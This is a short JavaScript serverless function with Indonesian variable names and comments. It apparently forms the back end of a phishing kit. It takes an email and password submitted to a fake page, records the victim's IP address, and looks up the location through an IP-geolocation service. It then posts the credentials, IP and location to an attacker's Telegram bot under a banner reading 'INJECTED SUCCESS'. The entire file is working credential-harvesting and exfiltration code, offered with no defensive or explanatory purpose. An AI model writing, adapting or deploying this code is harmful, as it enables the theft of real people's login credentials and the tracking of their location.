exports.handler = async (event) => {
  const TOKEN_BOT = process.env.TOKEN_BOT;
  const ID_TUJUAN = process.env.ID_TUJUAN;

  try {
    const { email, password } = JSON.parse(event.body);
    const ip = event.headers["x-forwarded-for"]?.split(",")[0].trim() || "Tidak diketahui";

    // Pakai layanan ipwhois.io yang lebih akurat
    let kota = "Tidak diketahui";
    let provinsi = "";
    let negara = "Indonesia";

    try {
      const res = await fetch(`https://ipwho.is/${ip}`);
      const data = await res.json();
      if (data.success) {
        kota = data.city || "Tidak diketahui";
        provinsi = data.region || "";
        negara = data.country || "Indonesia";
      }
    } catch (err) {
      // Jika gagal, tetap pakai nilai default
    }

    const pesan = `
🔥 RESULT PANEL SETTINGS 🔥
━━━━━━━━━━━━━━
👤 Owner: SEAN
📧 Email: ${email || "-"}
🔑 Pass: ${password || "-"}
📍 IP ADDRESS: ${ip}
🌍 LOCATION: ${kota}, ${provinsi}, ${negara}
━━━━━━━━━━━━━━
STATUS: INJECTED SUCCESS! 💦😈
    `;

    await fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: ID_TUJUAN,
        text: pesan,
        disable_web_page_preview: true
      })
    });

    return { statusCode: 200, body: "OK" };
  } catch (err) {
    return { statusCode: 500, body: "Gagal" };
  }
};
